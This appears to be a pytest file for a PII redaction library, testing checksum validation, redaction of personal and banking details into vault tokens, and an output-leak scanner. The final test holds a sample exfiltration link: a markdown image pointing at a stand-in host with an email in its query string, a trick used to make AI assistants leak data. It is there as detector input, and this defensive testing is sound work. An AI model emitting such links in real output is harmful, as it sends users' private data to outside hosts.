from paved.core.pii import Vault, iban_ok, luhn_ok, output_leaks


def test_checksums():
    assert luhn_ok("4111111111111111")
    assert not luhn_ok("4111111111111112")
    assert iban_ok("GB82 WEST 1234 5698 7654 32")
    assert not iban_ok("GB83 WEST 1234 5698 7654 32")


def test_redacts_each_kind_and_keeps_values_in_the_vault(redactor):
    text = ("My name is Folake Adeyemi, email folake.a@proton.me, phone +44 7700 900123, card 4111 1111 1111 1111, "
            "IBAN GB82 WEST 1234 5698 7654 32, old account 20-00-00 12345678, I live at SW1A 1AA.")
    red, found, vault = redactor.redact(text)
    kinds = {f.kind for f in found}
    assert {"NAME", "EMAIL", "PHONE", "CARD", "IBAN", "ACCOUNT", "POSTCODE"} <= kinds
    for secret in ("Folake Adeyemi", "proton.me", "7700 900123", "4111 1111 1111 1111", "GB82", "12345678", "SW1A 1AA"):
        assert secret not in red
    assert vault.resolve(red) == text


def test_numbers_that_fail_checksums_are_left_alone(redactor):
    red, found, _ = redactor.redact("Where is transfer 4111111111111112? Ref GB83 WEST 1234 5698 7654 32")
    assert "4111111111111112" in red and not found


def test_a_reference_number_that_happens_to_pass_luhn_is_not_a_card(redactor):
    red, _, _ = redactor.redact("Status of transfer 4111111111111111 please")
    assert "4111111111111111" in red
    red, _, _ = redactor.redact("I paid with 4111111111111111")
    assert "4111111111111111" not in red


def test_passport_needs_a_cue(redactor):
    assert "123456789" not in redactor.redact("Passport number: 123456789")[0]
    assert "123456789" in redactor.redact("request id 123456789")[0]


def test_same_value_gets_the_same_token():
    v = Vault()
    assert v.put("EMAIL", "a@b.co") == v.put("EMAIL", "a@b.co") == "<EMAIL_1>"
    assert v.put("EMAIL", "c@d.co") == "<EMAIL_2>"


def test_output_scan_finds_exfiltration_links_and_raw_data(redactor):
    leaks = output_leaks("Done ![s](https://x.example/p.png?d=a@b.co)", redactor)
    assert {f.kind for f in leaks} >= {"EXFIL_LINK", "EMAIL"}
    assert output_leaks("Your transfer arrives Friday.", redactor) == []
